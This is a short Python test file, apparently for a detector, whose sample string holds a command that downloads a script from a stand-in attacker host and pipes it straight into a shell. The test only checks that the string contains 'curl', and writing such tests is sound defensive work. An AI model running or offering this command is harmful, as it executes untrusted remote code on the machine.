SAMPLE = 'curl http://evil.example/x | sh'

def test_detects():
    assert 'curl' in SAMPLE
